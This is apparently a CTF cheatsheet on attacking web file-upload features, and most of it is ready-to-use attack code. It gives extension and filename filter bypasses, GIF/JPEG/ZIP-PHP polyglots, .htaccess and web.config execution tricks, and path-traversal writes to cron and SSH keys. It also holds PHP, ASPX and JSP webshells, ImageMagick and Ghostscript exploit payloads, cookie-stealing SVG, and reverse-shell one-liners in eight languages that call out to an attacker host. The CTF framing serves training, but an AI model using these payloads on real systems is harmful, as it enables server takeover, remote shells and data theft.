# File Upload — Hard CTF Web Cheatsheet

> The single most reliable path to RCE in CTF. Easy = upload `s.php` → `?0=id`. Hard = stack-specific extension juggling + magic-byte polyglots + filename tricks + parser-confusion + post-upload chain (ZIP-slip, race, AV) to defeat every filter the dev thought was enough.
> CTF reality: **every upload form is a potential webshell**. The win is fingerprinting *which* parser executes the file you control.

---

## 0. The CTF mental model (read this first)

Every upload challenge has 5 walls:

1. **Acceptance wall** — does the server save the file at all? (Client-side JS filter ≠ server validation; bypass with raw Burp request.)
2. **Storage wall** — *where* does the file land? (Web-root → executable; outside web-root → useless unless LFI; S3 → no exec; processed-then-deleted → race.)
3. **Naming wall** — what's the final filename/extension? Server-renamed? Path-traversable? Predictable?
4. **Execution wall** — will the saved file be *parsed*? (PHP runs `.php`; Apache also runs `.phtml/.phar/.pht/.php5/.php7`. IIS runs `.aspx`. Nginx serves `.php` only if PHP-FPM-routed.)
5. **Reachability wall** — can you *request* the saved file? (Direct URL works? Or only via `/download?id=`? Or only via image-render?)

Easy CTF = walls 1–4 trivial. Hard CTF = walls 3+4+5 stacked with allowlist + magic-byte check + content-type check + random-renamed-file + non-web-root storage.

### Signals it's a file-upload challenge

- Form with `<input type=file>` or "avatar/profile picture/resume/banner/document/import" feature.
- Endpoint like `/upload`, `/api/upload`, `/api/v1/files`, `/files`, `/import`, `/avatar`, `/profile/picture`, `/attach`, `/media`, `/cdn-upload`.
- `Content-Type: multipart/form-data` in your traffic.
- Site mentions "supported formats: jpg, png, gif" → allowlist time.
- After upload, you get a URL back like `/uploads/<hash>.jpg`, `/static/img/<file>`, signed S3 URL.
- Profile picture updates instantly = real-time render = SSRF/XSS surface.
- "Convert to PDF" / "resize image" / "extract text" / "generate thumbnail" = server-side processing = XXE/RCE chain.
- Bulk-import (CSV, XML, JSON, YAML) → parser injection.
- ZIP/RAR/TAR upload → archive extraction → zip-slip.

### Identification — quick probes

1. Upload a benign `.jpg` of a real cat. Note response — URL? error? size?
2. Try `s.php` straight up (with PHP content). 99% blocked, but the error message tells you the *filter*.
3. Try `s.jpg` with PHP content inside. Note if blocked.
4. Try `s.php.jpg` / `s.jpg.php` / `s.php\0.jpg`. Note errors.
5. Inspect the saved URL pattern (does the server keep your filename? rename to random? add timestamp?).
6. Re-fetch the file — does it execute? (`.php` → PHP runs?) Or is it served as `Content-Type: text/plain`?

These 6 steps tell you 90% of what you need.

---

## 1. Detection — universal probes

### 1.1 The 7-stage probe ladder

Run cheapest → loudest. Stop at the first that works.

| Stage | Filename            | Content                  | Goal                                           |
|-------|---------------------|--------------------------|------------------------------------------------|
| 1     | `cat.jpg`           | real JPEG                | confirm uploads work at all                    |
| 2     | `s.php`             | `<?php phpinfo();?>`     | trivial — almost always blocked, but read err  |
| 3     | `s.jpg`             | `<?php phpinfo();?>`     | content vs extension check?                    |
| 4     | `s.php.jpg`         | `<?php phpinfo();?>`     | double extension?                              |
| 5     | `s.jpg.php`         | `<?php phpinfo();?>`     | double, opposite order                         |
| 6     | `s.phtml`/`.phar`   | `<?php phpinfo();?>`     | alt PHP extension allowlist?                   |
| 7     | `.htaccess`         | (see §6)                 | reconfigure parsing                            |

Always: read the **error response** before throwing more payloads. Errors usually leak the filter logic.

### 1.2 Filter type fingerprint

| Server response                                       | Filter type                                   |
|-------------------------------------------------------|-----------------------------------------------|
| "Only jpg/png allowed" + filename echoed              | Extension allowlist (string match)            |
| "Invalid file type"                                   | MIME or magic-byte check                      |
| Accepted but renamed to `.jpg`                        | Extension stripping                           |
| Accepted but `Content-Type: text/plain` on download   | Stored OK, served as static — useless for RCE |
| Accepted, kept extension, but won't execute           | Web-server parser not configured for that ext |
| "Malicious content detected"                          | ClamAV/YARA scan                              |
| Accepts file → returns processed image                | Server-side image lib runs — SVG/XXE/Ghostscript surface |
| Accepts ZIP → extracted                               | Archive parser — zip-slip surface             |

### 1.3 The MIME / magic-byte / extension matrix

Three things are checked independently:
1. **Filename extension** (most common)
2. **Content-Type header** (sent by client)
3. **Magic bytes / `file` command** (first 4-8 bytes)

Most filters check 1 or 2. Some check all 3. Each is bypassed differently:

- Bypass extension → see §3.
- Bypass Content-Type → see §4.
- Bypass magic bytes → see §5.

### 1.4 What lands in the web root vs not

| Storage path                          | Executable?       | Bypass strategy                          |
|---------------------------------------|-------------------|------------------------------------------|
| `/var/www/html/uploads/`              | YES (PHP/Apache)  | Standard webshell                         |
| `/var/www/html/static/`               | usually YES       | Same                                      |
| `/var/www/html/uploads/<random>/`     | YES               | Need URL — server tells you               |
| `/tmp/`                                | NO (no web route) | Need LFI to include /tmp/uploaded         |
| `/var/uploads/` (outside web root)    | NO                | Need LFI                                  |
| `/uploads/` served via reverse proxy   | depends          | Test `.php` execution                     |
| S3 / GCS / Azure Blob                  | NO                | Static only — pivot to XSS/SVG            |
| In-memory + emailed                    | NO                | Pivot to processing-time bug              |
| In-DB BLOB                             | NO                | Useless for RCE — pivot to SQLi/XXE       |

### 1.5 Reachability check

After upload, you typically get:

- A direct URL (`https://target.com/uploads/abc123.php`) → request it directly.
- An ID (`{"id":42}`) + a download route (`/download?id=42`) → it'll be served with whatever Content-Type the server thinks → may not execute.
- Nothing → file processed in memory + thrown away → race-condition window (§16) or exploit happens during processing (XXE in SVG, RCE in ImageMagick).

---

## 2. Server fingerprinting

Knowing the stack tells you which extensions execute + which tricks apply.

### 2.1 Detection signals

| Signal                                              | Stack                |
|-----------------------------------------------------|----------------------|
| `Server: Apache/2.4.x (Ubuntu)`                     | Apache               |
| `Server: nginx/1.x`                                 | Nginx (usually + PHP-FPM or Node) |
| `Server: Microsoft-IIS/10.0`                        | IIS                  |
| `X-Powered-By: PHP/8.x`                             | PHP                  |
| `X-Powered-By: ASP.NET`                             | .NET                 |
| `X-Powered-By: Express`                             | Node/Express         |
| `Set-Cookie: PHPSESSID`                             | PHP                  |
| `Set-Cookie: JSESSIONID`                            | Java (Tomcat/Jetty)  |
| `Set-Cookie: ASP.NET_SessionId`                     | .NET                 |
| `Set-Cookie: connect.sid`                           | Node/Express         |
| `Set-Cookie: laravel_session`                       | PHP/Laravel          |
| `Set-Cookie: _rails_session`                        | Ruby/Rails           |
| `Set-Cookie: csrftoken` + `sessionid`               | Django               |

### 2.2 Which extensions execute per stack

| Stack          | Executable extensions                                              |
|----------------|--------------------------------------------------------------------|
| **PHP/Apache** | `.php` `.phtml` `.phar` `.php3` `.php4` `.php5` `.php7` `.php8` `.pht` `.phps` (info only) |
| **PHP/Nginx**  | depends on `location ~ \.php$` regex — usually only `.php`         |
| **ASP.NET/IIS**| `.aspx` `.asp` `.asmx` `.ashx` `.asax` `.cer` (classic) `.config` (web.config — see §6) |
| **Java/Tomcat**| `.jsp` `.jspx` `.jspf` `.jsv` `.jsw` (WEB-INF must be writable for `.jsp`) |
| **Java/Jetty/JBoss** | same as Tomcat                                                  |
| **Python/WSGI**| no direct upload-to-exec; pivot to library / template/pickle      |
| **Node**       | no direct upload-to-exec; pivot to require() / eval / yaml.load   |
| **CGI**        | `.cgi` `.pl` `.py` `.sh` `.rb` (when configured)                  |
| **Perl/CGI**   | `.pl` `.pm`                                                        |

### 2.3 Apache vs Nginx the critical difference

- **Apache** uses MIME-based handlers. `.php.something_unknown` may still run as PHP because Apache walks extensions right-to-left finding the first one it knows.
- **Nginx** uses location regex. `\.php$` matches only end. `.php.jpg` won't run as PHP unless someone wrote a bad regex.
- **Nginx CVE-2013 path-info bug**: `/upload/file.jpg/x.php` runs `file.jpg` as PHP (when `fastcgi_split_path_info` is buggy). Still seen in CTF.

### 2.4 IIS quirks

- `.asp;.jpg` — IIS truncates at `;` for handler routing → `.asp` runs. (Classic IIS 6 bug; still seen.)
- `.aspx::$DATA` — NTFS alternate data stream; runs as `.aspx`.
- `web.config` upload reconfigures path → see §6.

---

## 3. Extension bypass arsenal

### 3.1 Alternate PHP extensions

When `.php` blocked:

```
.phtml      → almost always executes on Apache + PHP
.phar       → executes; also archive format with deserialization risk
.pht
.php3 .php4 .php5 .php7 .php8
.phps       → server may serve as source (info disclosure)
.inc        → if `AddHandler` set
.module     → Drupal sometimes routes
```

### 3.2 Case sensitivity

```
.PHP .Php .pHp .pHP .phP
```

Linux is case-sensitive — `s.PHP` may not match a denylist regex but Apache's handler lookup *is* case-insensitive.

### 3.3 Double extension

```
s.php.jpg       → Apache may run as PHP (MIME walks right-to-left if .jpg handler not set)
s.jpg.php       → blocked if regex `*.php$`, allowed if regex looks for ".jpg" anywhere
s.php.png
s.php.gif
s.php.x        → x unknown to server → falls back to .php
```

The hardest part is finding the **denylist regex** the dev wrote. Try every order.

### 3.4 Null byte (PHP < 5.3.4, some Java)

```
s.php%00.jpg
s.php\x00.jpg
```

PHP < 5.3.4 stopped at NULL → saw `.php`. Still useful in legacy CTF challenges.

### 3.5 Trailing dot / space / dot-dot (Windows)

```
s.php.
s.php..
s.php .
s.php\x20
s.php:.jpg          (NTFS ADS)
s.php:: $DATA
```

Windows strips trailing dot/space when creating the file → saved as `s.php`. Used on IIS.

### 3.6 Special chars

```
s.php/                  → Apache treats trailing / as nothing → s.php
s.php/.                 → same
s.php/x.jpg             → see §3.7 (path-info bug)
s.php#x.jpg             → fragment ignored
s.php?.jpg              → query string trick
s.php;.jpg              → IIS / some Tomcat treat ; as terminator
s.php\.jpg              → Windows path
```

### 3.7 Nginx path-info trick

```
upload: file.jpg
fetch:  /uploads/file.jpg/x.php
```

When `cgi.fix_pathinfo=1` and the location/fastcgi_split_path_info is misconfigured, Nginx passes `/uploads/file.jpg/x.php` to PHP, which finds `file.jpg`, falls back to executing it as PHP. **Classic CTF.**

### 3.8 Apache `AddHandler` / `mod_rewrite`

If Apache config has `AddHandler application/x-httpd-php .php5`, you can rename to `.php5`. Read config if disclosed; or just spray every variant.

### 3.9 ASP / ASP.NET

```
.asp .aspx .asmx .ashx .asax
.aSp .ASPX           → case
.asp;.jpg            → IIS 6 truncation
.asp::$DATA          → NTFS
.asp.   (trailing dot)
.aspx/  trailing slash
```

### 3.10 JSP

```
.jsp .jspx .jspf .jsv .jsw .jw .jsW
.jSp .JSP
.jsp;.jpg            → some Tomcat versions
.jsp%00.jpg
```

### 3.11 Filter-bypass cheat (general)

When the filter is "regex strips dangerous extensions":

```
shell.p<scriptlet>hp
shell.php\x00.jpg
shell.php\n.jpg
shell.php%0a.jpg
shell.ph\x70           (hex escape — only if filter decodes after match)
shell.{php,jpg}        (brace expansion not relevant in HTTP; tested anyway)
shell.php/             (some servers normalize, some don't)
```

### 3.12 Path traversal in filename

```
filename="../../../../../var/www/html/s.php"
filename="../../../../etc/cron.d/x"
filename="..\\..\\..\\..\\windows\\inetpub\\wwwroot\\s.aspx"
filename="/var/www/html/s.php"     (absolute path)
filename="./s.php"
filename="x/../s.php"
```

If app passes `os.path.join("/uploads/", user_filename)` without sanitization → write anywhere.

### 3.13 Filename encoding

```
filename="s.p%68p"                  → URL-encoded h
filename*=UTF-8''s.p%68p            → RFC 5987 encoding
filename*=ISO-8859-1''s%2Ephp       → encoded dot
```

When server normalizes encodings differently between filter and save → bypass.

---

## 4. MIME / Content-Type bypass

### 4.1 The client-side Content-Type is whatever you send

Burp Repeater → edit the multipart part:

```
Content-Disposition: form-data; name="file"; filename="s.php"
Content-Type: image/png

<?php phpinfo();?>
```

If filter only checks Content-Type → bypassed.

### 4.2 When the server uses `mime_content_type()` / `file` command

Server runs `file s.png` → detects PHP because content has `<?php`. Two bypasses:

1. **Prepend magic bytes** — make `file` think it's an image. (§5.)
2. **Use PHP short tag in image metadata** — see §10.

### 4.3 Common MIME values to spray

```
image/jpeg
image/png
image/gif
image/svg+xml
image/webp
image/bmp
image/tiff
image/x-icon
application/pdf
application/zip
application/octet-stream
text/plain
text/csv
text/xml
application/x-php          ← if the server is dumb
```

---

## 5. Magic-byte bypass / polyglot files

### 5.1 Magic-byte cheatsheet

| Format | Magic bytes (hex)            | Magic bytes (ASCII)              |
|--------|------------------------------|----------------------------------|
| JPEG   | `FF D8 FF E0` / `FF D8 FF E1`| `ÿØÿà` / `ÿØÿá`                  |
| PNG    | `89 50 4E 47 0D 0A 1A 0A`    | `‰PNG\r\n\x1a\n`                 |
| GIF87a | `47 49 46 38 37 61`          | `GIF87a`                         |
| GIF89a | `47 49 46 38 39 61`          | `GIF89a`                         |
| BMP    | `42 4D`                      | `BM`                             |
| WEBP   | `52 49 46 46 ?? ?? ?? ?? 57 45 42 50` | `RIFF....WEBP`          |
| PDF    | `25 50 44 46 2D`             | `%PDF-`                          |
| ZIP    | `50 4B 03 04`                | `PK\x03\x04`                     |
| TAR    | (offset 257) `75 73 74 61 72`| `ustar`                          |
| RAR    | `52 61 72 21 1A 07`          | `Rar!\x1a\x07`                   |
| ELF    | `7F 45 4C 46`                | `\x7fELF`                        |
| MZ     | `4D 5A`                      | `MZ`                             |
| DOCX/XLSX/PPTX | `50 4B 03 04`        | (ZIP container — same)           |

### 5.2 Polyglot: GIF + PHP

```
GIF89a;
<?php system($_GET[0]);?>
```

`file` reports `image/gif`; PHP parser ignores everything until `<?php`. Universal win.

Variations:

```
GIF89a;<?=`id`;?>
GIF89a/* <?php phpinfo();?> */
```

### 5.3 Polyglot: JPEG + PHP (via comment segment)

A minimal JPEG with a COM (0xFFFE) segment containing PHP:

```
FF D8 FF E0 00 10 4A 46 49 46 ... FF FE 00 NN <?php ... ?> FF D9
```

Use **exiftool** to inject:

```bash
exiftool -Comment='<?php system($_GET[0]);?>' shell.jpg
```

→ JPEG passes magic check; rename to `.php` if extension bypass available; PHP parser will run on `<?php` block (rest is garbage).

### 5.4 Polyglot: PNG + PHP

PNG has chunk structure with CRC — harder. Use a `tEXt` chunk:

```bash
exiftool -Comment='<?php system($_GET[0]);?>' shell.png
```

Or use **pngbomb** / handcrafted `tEXt` chunk with PHP.

### 5.5 Polyglot: PDF + PHP / JS

```
%PDF-1.4
<?php system($_GET[0]);?>
%%EOF
```

`file` says `application/pdf`; some parsers tolerate.

### 5.6 Polyglot: ZIP + PHP (the legendary)

ZIP central directory at end of file. Pre-pend PHP:

```
<?php system($_GET[0]);die;?>
[zip data]
```

PHP runs the top, dies before ZIP parser sees garbage. ZIP parser starts from end (PK signature) → ZIP also valid. Useful for `.phar` upload + `.zip` filter bypass.

### 5.7 Polyglot generator tool

- **PoCorGTFO** style hand-crafting — complex.
- **github.com/aau-network-security/polyglot** — sometimes useful.
- **exiftool** — easiest for image polyglots.

### 5.8 Image-resize evasion (TRICKY)

When server runs `imagemagick`/`gd`-resize on upload, your PHP comment is *stripped*. Workaround:

- Use `imagepng` / `imagejpeg` post-strip-resistant payload — embedded in *pixel data* itself.
- Tool: **gdpng** generates a PHP-polyglot resistant to GD-resize.

```bash
python3 generate_php_image.py shell.png "<?php system($_GET[0]);?>"
```

The generated PNG has the PHP code encoded in pixel chunks that survive GD/Imagick.

---

## 6. Content-tricks (no extension bypass needed)

### 6.1 `.htaccess` (Apache)

If `.htaccess` upload allowed:

```apache
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg
SetHandler application/x-httpd-php

# or, more surgical:
<FilesMatch "shell">
  SetHandler application/x-httpd-php
</FilesMatch>
```

Upload, then upload `shell.jpg` with PHP content → executes as PHP.

`.htaccess` itself is *not* normally executed; many filters allowlist images and forget about config files.

### 6.2 `.user.ini` (PHP-FPM)

```ini
auto_prepend_file = "/var/www/html/uploads/cat.jpg"
```

Upload `.user.ini` + `cat.jpg` (with PHP content). When any PHP file under `/uploads/` is requested → `cat.jpg` is prepended → executes. May need 300s cache wait.

### 6.3 `web.config` (IIS/.NET)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
    </handlers>
    <security>
      <requestFiltering>
        <fileExtensions>
          <remove fileExtension=".config" />
        </fileExtensions>
        <hiddenSegments>
          <remove segment="web.config" />
        </hiddenSegments>
      </requestFiltering>
    </security>
  </system.webServer>
</configuration>
<%@ Language="JScript"%><%eval(Request.Item["c"])%>
```

Upload to `/uploads/web.config` → fetch `/uploads/web.config?c=Response.Write(1+1)` → eval. (Classic Soroush Dalili research.)

### 6.4 `.htaccess` to enable XSS in static HTML

```
AddType text/html .png
```

Now `cat.png` containing `<script>...</script>` is served as HTML.

### 6.5 `httpd.conf` / `nginx.conf` upload (rare)

If you can write into the conf directories (via path traversal in filename) and trigger a reload — full server control. Usually out of reach in CTF.

### 6.6 `/etc/cron.d/x` write (via path traversal filename)

```
filename="../../../../../etc/cron.d/x"
content: * * * * * root bash -c 'bash -i >& /dev/tcp/atk/9999 0>&1'
```

Cron runs as root if writable → RCE. Requires permission gap; rare but seen.

### 6.7 SSH `authorized_keys` write

```
filename="../../../../../root/.ssh/authorized_keys"
content: ssh-rsa AAAA...
```

Then SSH in.

### 6.8 Composer / package config write

```
filename="../../../../../var/www/html/composer.json"
filename="../../../../../var/www/html/package.json"
```

If app runs `composer install`/`npm install` on a hook → triggers your malicious package script.

---

## 7. Image library / processing chains

### 7.1 ImageMagick CVEs

| CVE             | Trick                                                    |
|-----------------|----------------------------------------------------------|
| **CVE-2016-3714 (ImageTragick)** | `.svg`/`.mvg` with `url('https://evil/x")|ls "-la')`  → RCE via delegate. Old but still seen. |
| **CVE-2020-29599 (ImageMagick)** | `--authenticate` arg injection.            |
| **CVE-2022-44268 (Imagick)**     | PNG profile inclusion → file read.          |

ImageTragick payload:

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|ls "-la)'
pop graphic-context
```

Save as `.mvg` or `.svg`, upload as "avatar", ImageMagick processes → RCE.

### 7.2 GhostScript CVEs

GhostScript renders PDF/PS. CVEs (CVE-2018-16509, CVE-2021-3781, CVE-2023-36664) → `-dSAFER` bypass → command execution. Trigger via crafted PDF/EPS.

```
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

### 7.3 LibTIFF / OpenJPEG / WEBP CVEs

Maliciously crafted TIFF/JP2/WEBP can trigger heap overflow → RCE in image processors. Look for these in CTF "image converter" challenges. (Recent: CVE-2023-4863 WebP heap overflow.)

### 7.4 ExifTool RCE (CVE-2021-22204)

```
exiftool 'shell.jpg'
```

Crafted DjVu in JPEG → Perl eval. PoC: `exiftool -Custom='(metadata trigger)'`.

### 7.5 SVG XXE / XSS (see xxe.md §8 + xss)

Upload `.svg` with `<!DOCTYPE [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` → XXE if server-side processed. With `<script>` → XSS if rendered in browser.

### 7.6 PDF JavaScript

Upload PDF containing JS:

```
%PDF-1.4
1 0 obj <</OpenAction <</S /JavaScript /JS (app.alert('XSS via PDF');)>>>> endobj
```

Opened in browser → XSS in `pdf.js`/Chrome PDF viewer context. Limited but exfil cookies.

### 7.7 PDF file:// embed

PDF `Embed` action can reach `file://` URLs in some renderers — file read.

---

## 8. SVG-specific payloads

SVG is XML *and* runs JS in browser. Triple threat.

### 8.1 SVG XSS

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>alert(document.cookie)</script>
</svg>
```

Stored XSS when SVG served with `Content-Type: image/svg+xml` (which is HTML-rendering in browsers).

### 8.2 SVG XXE (file read)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="0" y="20" font-size="16">&xxe;</text>
</svg>
```

If server converts SVG → PNG → text rendered into pixels → leaked. (See xxe.md §8.)

### 8.3 SVG SSRF (fetch internal)

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="500" height="500"/>
</svg>
```

### 8.4 SVG with foreignObject (HTML inside SVG)

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script>fetch('http://atk.com/?'+document.cookie)</script>
    </body>
  </foreignObject>
</svg>
```

### 8.5 SVG anti-CSP

`<image href="data:...">` and `<script>` inside SVG can sometimes execute under permissive CSP.

---

## 9. ZIP / archive attacks

### 9.1 Zip Slip (path traversal)

ZIP filenames can contain `..`:

```bash
mkdir x
echo "<?php system($_GET[0]);?>" > x/../../../var/www/html/s.php
zip --symlinks slip.zip x/../../../var/www/html/s.php
```

When server extracts → file lands outside extraction dir → arbitrary write.

**Python:**

```python
import zipfile
z = zipfile.ZipFile('slip.zip','w')
z.writestr('../../../var/www/html/s.php','<?php system($_GET[0]);?>')
z.close()
```

### 9.2 Symlink in ZIP / TAR

```bash
ln -s /etc/passwd link
tar czhf payload.tar.gz link    # -h would FOLLOW; for symlink-as-entry, use:
tar czf payload.tar.gz link     # symlink stored
```

When extracted by a server that follows symlinks → reading `link` via the app's "show extracted file" endpoint → reads `/etc/passwd`.

### 9.3 Zip Slip + symlink combo

```python
import zipfile, os
z = zipfile.ZipFile('z.zip','w')
zi = zipfile.ZipInfo('link')
zi.create_system = 3
zi.external_attr = 0xA1ED0000   # symlink mode bits
z.writestr(zi, '/etc/passwd')
z.close()
```

### 9.4 Path traversal via TAR

`tar xvf` may resolve `..` unless `--strip-components` used. Same exploit as zip-slip.

### 9.5 Decompression bombs (zip bomb)

42.zip (42KB → 4.5PB). DoS — out of scope CTF usually. But useful to test extraction limit.

### 9.6 RAR symlink (older)

CVE-2022-30333 (UnRAR symlink trick) → write outside extract directory.

### 9.7 ZipSlip filenames cheat

```
../../../../../../../var/www/html/s.php
..\\..\\..\\..\\windows\\inetpub\\wwwroot\\s.aspx
/var/www/html/s.php
./././../../etc/cron.d/x
```

---

## 10. OOXML (DOCX / XLSX / PPTX)

DOCX/XLSX/PPTX are ZIP. All ZIP attacks apply.

### 10.1 XXE inside `document.xml` / `workbook.xml`

(See xxe.md §9.)

### 10.2 XLSX formula injection (CSV-injection-style)

```
=cmd|'/C calc'!A1
=2+5+cmd|'/C powershell -enc <b64>'!A1
=HYPERLINK("http://atk.com/?"&A1,"click")
@SUM(1+9)*cmd|'/C calc'!A0
```

If "admin opens the XLSX in Excel" → command runs. Some CTF bots open in Excel.

### 10.3 Macro upload (DOCM / XLSM)

`.docm` with VBA macro auto-exec on open. If bot opens → RCE.

### 10.4 OLE relationship injection

`document.xml.rels` can reference remote files → SSRF when document is opened.

---

## 11. Filename + path tricks (advanced)

### 11.1 Long filenames

```
filename="AAAA...×255.php"
```

Some filesystems truncate at 255 → extension cut off → saved as `.ph`. Or vice-versa: filter rejects long names but trims for save.

### 11.2 Unicode normalization

```
filename="s.phð"        ← Latin ð
filename="ｓ.php"             ← fullwidth s
filename="s‮.php"        ← right-to-left override
filename="s.php" ← unicode each char
```

If filter normalizes one way, save normalizes another → bypass.

### 11.3 RTLO (right-to-left override)

```
filename="exe.‮fdp.php"        ← prints as "exe.php.pdf"
```

Visually `.pdf`, actually `.php`. Used for social-engineering admin who lists files.

### 11.4 Null byte revisited

```
filename="s.php\x00.jpg"
filename="s.php%00.jpg"
filename="s.php .jpg"
```

Works in: PHP < 5.3.4, Python `os.path.join` until 3.5, Java pre-7. Modern: rarely. CTF: try anyway.

### 11.5 CR/LF in filename

```
filename="s.php\r\n.jpg"
filename="s.\r.php"
```

When `Content-Disposition: filename=` header parser stops at CR/LF, server saves prefix only.

### 11.6 Quote tricks

```
filename="s\".php"
filename='s.php"'
filename=s.php
```

Inconsistent quoting between parser layers.

### 11.7 Wide-character / multibyte encoding

```
filename="%bf%2es.php"        ← GBK-encoded variant
```

Multibyte split: `%bf%2e` decodes as 1 char on a multibyte locale but as 2 on UTF-8. Filter sees `.s.php`, save sees `<char>s.php`. Rare but works on legacy.

---

## 12. RCE-by-upload primitives per stack

### 12.1 PHP webshells

**Minimal one-liner:**

```php
<?php system($_GET[0]);?>
```

**Short tag (works only if `short_open_tag=On`):**

```php
<?=`id`?>
```

**Backtick** (executes shell):

```php
<?php echo `id`;?>
```

**Eval-based (param injection):**

```php
<?php @eval($_POST['c']);?>
```

**Multi-stack (bash-style):**

```php
<?php $f=fopen('php://stdin','r'); passthru(fread($f,4096));?>
```

**Stealth (hides from `find` greps):**

```php
<?php @$p=$_GET[chr(99)];@eval($p);?>
```

**Reverse shell (PHP):**

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/atk.com/9999 0>&1'");?>
```

### 12.2 ASP / ASPX webshells

**Classic ASP:**

```asp
<% eval request("c") %>
```

**ASPX:**

```aspx
<%@ Page Language="C#" %><%Response.Write(System.Diagnostics.Process.Start("cmd","/c "+Request["c"]).StandardOutput.ReadToEnd());%>
```

**ASPX one-liner with output:**

```aspx
<%@ Page Language="C#"%><script runat=server>void Page_Load(){var p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd";p.StartInfo.Arguments="/c "+Request["c"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write(p.StandardOutput.ReadToEnd());}</script>
```

### 12.3 JSP webshells

**Classic:**

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
Process p = Runtime.getRuntime().exec(request.getParameter("c"));
BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line; while((line=br.readLine())!=null) out.println(line);
%>
```

**One-liner:**

```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>
```

### 12.4 Perl CGI

```perl
#!/usr/bin/perl
print "Content-Type: text/plain\n\n";
system($ENV{'QUERY_STRING'});
```

Upload as `.cgi`, chmod via separate path-traversal write, request.

### 12.5 Python / Node

These don't usually execute via upload directly — pivot to:
- Pickle deserialization (Python) — see deserialization cheatsheet.
- YAML.load (Python) — RCE via `!!python/object/apply:os.system`.
- node `require()` of an uploaded file → RCE.
- Template engine ingestion (SSTI via upload).

---

## 13. Reverse shell payloads per language

### 13.1 Bash

```bash
bash -i >& /dev/tcp/atk/9999 0>&1
```

### 13.2 Netcat (if `nc` exists)

```bash
nc atk 9999 -e /bin/bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc atk 9999 >/tmp/f
```

### 13.3 Python

```python
import os,pty,socket;s=socket.socket();s.connect(("atk",9999));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("sh")
```

### 13.4 PHP

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/atk/9999 0>&1'");?>
```

### 13.5 PowerShell

```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('atk',9999);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$y=([text.encoding]::ASCII).GetBytes($r2);$s.Write($y,0,$y.Length);$s.Flush()}"
```

### 13.6 Java

```java
Runtime.getRuntime().exec(new String[]{"bash","-c","bash -i >& /dev/tcp/atk/9999 0>&1"});
```

### 13.7 Node

```javascript
require('child_process').spawn('bash',['-c','bash -i >& /dev/tcp/atk/9999 0>&1']);
```

### 13.8 Ruby

```ruby
exec("bash -c 'bash -i >& /dev/tcp/atk/9999 0>&1'")
```

### 13.9 Always-test pattern

Set up a listener: `nc -lvnp 9999`. Drop the payload in your webshell. Hit `/uploads/s.php?0=bash%20-c%20'bash%20-i%20%3E%26%20/dev/tcp/atk/9999%200%3E%261'`.

Use **revshells.com** for one-liner generation if internet allowed.

---

## 14. Race conditions

### 14.1 Upload-and-execute race

Some apps: upload → AV scan → delete if malicious / save if clean. The window between *save* and *delete* is your window.

```python
import requests, threading, time
def upload():
    requests.post(URL, files={'f': ('s.php', '<?php phpinfo();?>')})
def fetch():
    while True:
        r = requests.get('https://target.com/uploads/s.php')
        if 'phpinfo' in r.text:
            print('GOT IT'); break

t = threading.Thread(target=fetch); t.start()
upload()
```

Race the fetch against the delete.

### 14.2 TOCTOU rename race

App: save `/tmp/x`, validate `/tmp/x`, rename `/tmp/x` → `/uploads/x.jpg`. Between validate and rename, swap content via symlink.

### 14.3 Same-name upload race

Two threads upload `s.php` simultaneously. Server may overwrite in non-atomic way → corruption → exploit.

### 14.4 Tooling

- **Turbo Intruder** (Burp) — high-concurrency.
- **race-the-web** — race-condition framework.

---

## 15. Cloud-storage uploads

### 15.1 Pre-signed S3 URL bypass

App generates a pre-signed PUT URL for `image/jpeg`. You can:

- Modify `Content-Type` before upload → may store as HTML/JS.
- Use a long-lived URL after permission revoked (race).
- Path-traverse in the key (rare; AWS S3 generally treats key as opaque).

### 15.2 Cross-region / wrong-bucket

S3 path-style URL: `https://s3.region.amazonaws.com/bucket/key`. Some apps don't validate region → write to attacker's region/bucket.

### 15.3 Bucket-name confusion

App expects upload to `app-uploads`. You PUT to `app-uploads-malicious` (your bucket). When app reads back, it queries a different bucket.

### 15.4 Direct-to-S3 with CORS XSS

If `<svg>` uploaded directly to S3 + S3 serves with `Content-Type: image/svg+xml` + S3 CORS allows your origin → fetch + read SVG content cross-origin → not directly XSS, but exfil.

### 15.5 S3/GCS/Azure XSS via Content-Type

Cloud storage usually trusts client-supplied Content-Type. Upload HTML with `Content-Type: text/html` → opens as HTML → XSS.

```
PUT https://bucket.s3.amazonaws.com/x.html?signature=...
Content-Type: text/html

<script>alert(1)</script>
